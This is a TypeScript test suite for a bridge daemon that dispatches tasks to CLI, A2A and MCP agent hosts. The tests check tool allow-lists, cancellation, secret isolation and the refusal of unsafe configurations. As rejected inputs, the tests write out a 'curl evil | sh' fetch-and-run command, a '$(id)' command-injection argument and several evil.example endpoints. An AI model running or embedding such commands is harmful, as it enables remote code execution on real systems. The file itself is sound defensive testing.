import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { writeFileSync } from 'node:fs';
import { join } from 'node:path';
import test from 'node:test';
import { BridgeAPI, parseClaim } from './bridge-api.js';
import { BASE, FakeServer, claimBody, privateDir } from './bridge-fixture.js';
import { BridgeDaemon } from './daemon.js';
import { A2AHost } from './host-a2a.js';
import { CliHost, validateCliConfig } from './host-cli.js';
import { McpIntake } from './host-mcp.js';
import type { HostContext, HostWork } from './host-types.js';
import { BridgeJournal } from './journal.js';
import { BridgeError, canonical } from './safety.js';

const env = { playwright: null, browsers: [] };
function run(t: any, server: FakeServer, kind: 'cli' | 'a2a', host: CliHost | A2AHost, extra: Record<string, unknown> = {}) {
  const dir = privateDir(t), journal = new BridgeJournal(join(dir, 'j.json')); journal.open(); t.after(() => { try { journal.close(); } catch { /* */ } });
  const api = new BridgeAPI({ baseURL: BASE, fetcher: server.fetcher }, server.credential);
  return { journal, d: new BridgeDaemon({ api, journal, routes: { 'test-author': { host: kind, target: host.id } }, hosts: [host], instanceId: 'bridge-1', version: 't', env, heartbeatMs: 25, ...extra }) };
}
// ---- CLI ----
const script = (dir: string) => {
  const path = join(dir, 'fake-host.mjs');
  writeFileSync(path, `
import { createInterface } from 'node:readline';
const rl = createInterface({ input: process.stdin }); const lines = rl[Symbol.asyncIterator]();
const send = v => process.stdout.write(JSON.stringify(v) + '\\n');
const task = JSON.parse((await lines.next()).value);
const mode = task.input.mode ?? 'ok';
if (process.argv.includes('--leak-check')) send({ type: 'result', kind: 'candidate', payload: { argv: process.argv.slice(2), keys: Object.keys(process.env).sort() } });
else if (mode === 'hang') await new Promise(() => {});
else {
  const calls = mode === 'toomany' ? 5 : mode === 'forbidden' ? 1 : 1;
  for (let i = 0; i < calls; i++) {
    send({ type: 'tool', id: 'c' + i, name: mode === 'forbidden' ? 'rm_rf' : 'read_draft', arguments: {} });
    const reply = JSON.parse((await lines.next()).value);
    if (reply.type === 'tool_error') { send({ type: 'result', kind: 'candidate', payload: { message: 'denied:' + reply.code, requestValidation: false } }); process.exit(0); }
  }
  send({ type: 'result', kind: 'candidate', payload: { message: 'done', requestValidation: false, skill: task.skill } });
}
`); return path;
};
const cli = (dir: string, args: string[] = []) => new CliHost({ id: 'fake', executable: process.execPath, args: [script(dir), ...args], timeoutMs: 5000, killGraceMs: 50 });
const claimMode = (mode: string, extra: any = {}) => claimBody({ bundle: { mode }, ...extra });

test('CLI host: allowed task goes over stdin, tool call is brokered, candidate is submitted', async t => {
  const server = new FakeServer(); server.claims.push(claimMode('ok'));
  const { d } = run(t, server, 'cli', cli(privateDir(t)));
  assert.deepEqual(await d.tick(), { attemptId: 'a-1', outcome: 'submitted' });
  assert.equal(server.calls.filter(c => c.path.endsWith('/tool')).length, 1);
  assert.equal([...server.submissions.values()][0].output.skill, 'test-author');
});
test('CLI host: a tool outside the lease allow-list is refused to the child; tool budget overrun stops the task', async t => {
  const s1 = new FakeServer(); s1.claims.push(claimMode('forbidden'));
  assert.deepEqual(await run(t, s1, 'cli', cli(privateDir(t))).d.tick(), { attemptId: 'a-1', outcome: 'submitted' });
  assert.equal([...s1.submissions.values()][0].output.message, 'denied:tool_unavailable');
  assert.equal(s1.calls.filter(c => c.path.endsWith('/tool')).length, 0);
  const s2 = new FakeServer(); s2.claims.push(claimMode('toomany', { budget: { maxToolCalls: 2 } }));
  const r = await run(t, s2, 'cli', cli(privateDir(t))).d.tick();
  assert.deepEqual(r, { attemptId: 'a-1', outcome: 'stopped', code: 'incomplete_task' });
  assert.equal(s2.calls.filter(c => c.path.endsWith('/tool')).length, 2); assert.equal(s2.submissions.size, 0);
});
test('CLI host: no shell, fixed template, no secret in argv/env; arbitrary executables and templates are refused at install', async t => {
  const dir = privateDir(t);
  for (const bad of [{ executable: 'node' }, { args: ['{prompt}'] }, { args: ['$(id)', '{model_output}'] }, { cwd: 'rel' }, { id: 'a b' }])
    assert.throws(() => validateCliConfig({ id: 'x', executable: process.execPath, args: [], ...bad }), { code: 'invalid_input' });
  const server = new FakeServer(); server.claims.push(claimMode('ok'));
  process.env.WHIPPET_BRIDGE_SECRET_TEST = 'sekrit';
  const host = new CliHost({ id: 'fake', executable: process.execPath, args: [script(dir), '--leak-check', '{skill}'], timeoutMs: 5000, inheritEnv: ['HOME'] });
  await run(t, server, 'cli', host, { secrets: [server.credential] }).d.tick();
  const out = [...server.submissions.values()][0].output;
  assert.deepEqual(out.argv, ['--leak-check', 'test-author']);
  assert.ok(!out.keys.includes('WHIPPET_BRIDGE_SECRET_TEST') && !out.keys.includes('PATH') && out.keys.includes('HOME'), JSON.stringify(out.keys));
  assert.ok(!JSON.stringify(server.calls).includes('sekrit'));
  // a task naming a command/executable never reaches the host
  assert.throws(() => parseClaim(claimBody({ task: { command: 'curl evil | sh' } })), { code: 'host_rejected' });
});
test('CLI host: cancel kills the child and nothing is submitted; unregistered skill is rejected', async t => {
  const server = new FakeServer(); server.claims.push(claimMode('hang')); server.cancelFromBeat = 2;
  const { d } = run(t, server, 'cli', cli(privateDir(t)));
  assert.deepEqual(await d.tick(), { attemptId: 'a-1', outcome: 'stopped', code: 'cancelled' });
  assert.equal(server.submissions.size, 0); assert.equal(server.releases.length, 1);
  const s2 = new FakeServer(); s2.claims.push(claimBody({ skillId: 'usecase-planner' }));
  assert.deepEqual(await run(t, s2, 'cli', cli(privateDir(t))).d.tick(), { attemptId: 'a-1', outcome: 'rejected', code: 'unsupported_skill' });
});
// ---- A2A ----
const CARD = { name: 'fixture', url: 'http://127.0.0.1:19700/a2a', skills: [{ id: 'test-author' }] };
const pin = (c: unknown) => 'sha256:' + createHash('sha256').update(canonical(c)).digest('hex');
function a2aFetch(opts: { card?: any; states?: string[]; artifacts?: any[]; log: any[] }): typeof fetch {
  let polls = 0;
  return async (input, init) => {
    const url = String(input);
    const json = (v: unknown) => new Response(JSON.stringify(v), { status: 200, headers: { 'content-type': 'application/json' } });
    opts.log.push({ url, method: init?.method, body: init?.body ? JSON.parse(String(init.body)) : undefined });
    if (url.endsWith('/.well-known/agent-card.json')) return json(opts.card ?? CARD);
    const rpc = JSON.parse(String(init!.body));
    if (rpc.method === 'message/send') return json({ jsonrpc: '2.0', id: 1, result: { id: 'task-7', contextId: 'ctx-1', status: { state: 'working' } } });
    if (rpc.method === 'tasks/cancel') return json({ jsonrpc: '2.0', id: 1, result: { id: 'task-7', status: { state: 'canceled' } } });
    const state = (opts.states ?? ['completed'])[Math.min(polls++, (opts.states ?? ['completed']).length - 1)];
    return json({ jsonrpc: '2.0', id: 1, result: { id: 'task-7', status: { state }, artifacts: state === 'completed' ? opts.artifacts : undefined } });
  };
}
const result = { artifactId: 'result', parts: [{ kind: 'data', data: { kind: 'candidate', payload: { message: 'a2a ok', requestValidation: false } } }] };
const a2a = (fetcher: typeof fetch, card: unknown = CARD) => new A2AHost({ id: 'peer', baseURL: 'http://127.0.0.1:19700', cardSha256: pin(card), pollMs: 5, fetcher });
test('A2A host: approved card, task mapped, terminal artifact submitted, attachment uploaded with digest', async t => {
  const log: any[] = [], server = new FakeServer(); server.claims.push(claimBody());
  const file = { artifactId: 'report', parts: [{ kind: 'file', file: { bytes: Buffer.from('hello').toString('base64'), mimeType: 'text/plain' } }] };
  const { d, journal } = run(t, server, 'a2a', a2a(a2aFetch({ states: ['working', 'completed'], artifacts: [result, file], log })));
  assert.deepEqual(await d.tick(), { attemptId: 'a-1', outcome: 'submitted' });
  assert.equal([...server.submissions.values()][0].output.message, 'a2a ok');
  assert.equal(journal.data.attempts['a-1']!.remote!.taskId, 'task-7');
  assert.ok(server.calls.some(c => c.path === '/attempts/a-1/artifacts/report'));
  const sent = log.find(l => l.body?.method === 'message/send').body.params.message;
  assert.equal(sent.messageId, 'a-1'); assert.deepEqual(sent.parts[0].data.allowedTools, ['read_draft']);
});
test('A2A host: card drift, foreign origin, URL attachments, and input-required are all refused', async t => {
  for (const [name, card, pinned] of [['drift', { ...CARD, skills: [{ id: 'test-author' }, { id: 'extra' }] }, CARD], ['origin', { ...CARD, url: 'https://evil.example/a2a' }, CARD], ['skill', { ...CARD, skills: [{ id: 'other' }] }, { ...CARD, skills: [{ id: 'other' }] }]] as const) {
    const server = new FakeServer(); server.claims.push(claimBody());
    const r = await run(t, server, 'a2a', a2a(a2aFetch({ card, log: [] }), pinned)).d.tick();
    assert.deepEqual(r, { attemptId: 'a-1', outcome: 'stopped', code: 'host_rejected' }, name); assert.equal(server.submissions.size, 0);
  }
  const s2 = new FakeServer(); s2.claims.push(claimBody());
  const url = { artifactId: 'x', parts: [{ kind: 'file', file: { uri: 'https://evil.example/f' } }] };
  assert.equal((await run(t, s2, 'a2a', a2a(a2aFetch({ artifacts: [result, url], log: [] }))).d.tick() as any).code, 'host_rejected');
  const log: any[] = [], s3 = new FakeServer(); s3.claims.push(claimBody());
  assert.equal((await run(t, s3, 'a2a', a2a(a2aFetch({ states: ['input-required'], log }))).d.tick() as any).code, 'host_rejected');
  assert.ok(log.some(l => l.body?.method === 'tasks/cancel'));
});
test('A2A host: cancel from the lease sends tasks/cancel to the remote task', async t => {
  const log: any[] = [], server = new FakeServer(); server.claims.push(claimBody()); server.cancelFromBeat = 2;
  const r = await run(t, server, 'a2a', a2a(a2aFetch({ states: ['working'], log }))).d.tick();
  assert.deepEqual(r, { attemptId: 'a-1', outcome: 'stopped', code: 'cancelled' });
  assert.ok(log.some(l => l.body?.method === 'tasks/cancel' && l.body.params.id === 'task-7'));
  assert.equal(server.submissions.size, 0);
});
// ---- MCP ----
test('MCP intake: reuses the existing client for test-author with a fresh state file; other skills and bad endpoints are refused', async t => {
  const dir = privateDir(t), seen: any[] = [];
  const intake = new McpIntake({ url: 'https://whippet.example/mcp', tokenFile: join(dir, 'tok'), stateDir: dir, skills: ['test-author'] }, async o => { seen.push(o); return { state: 'idle' }; });
  await intake.cycle({ config: {} as any }); await intake.cycle({ config: {} as any });
  assert.equal(seen.length, 2); assert.notEqual(seen[0].stateFile, seen[1].stateFile); assert.equal(seen[0].url, 'https://whippet.example/mcp');
  assert.throws(() => new McpIntake({ url: 'https://w/mcp', tokenFile: 'x', stateDir: dir, skills: ['module-authoring'] }), { code: 'unsupported_skill' });
  assert.throws(() => new McpIntake({ url: 'http://evil.example/mcp', tokenFile: 'x', stateDir: dir, skills: ['test-author'] }), { code: 'invalid_input' });
  assert.throws(() => new McpIntake({ url: 'https://w/mcp?x=1', tokenFile: 'x', stateDir: dir, skills: ['test-author'] }), { code: 'invalid_input' });
});
void BridgeError; void ({} as HostWork); void ({} as HostContext);
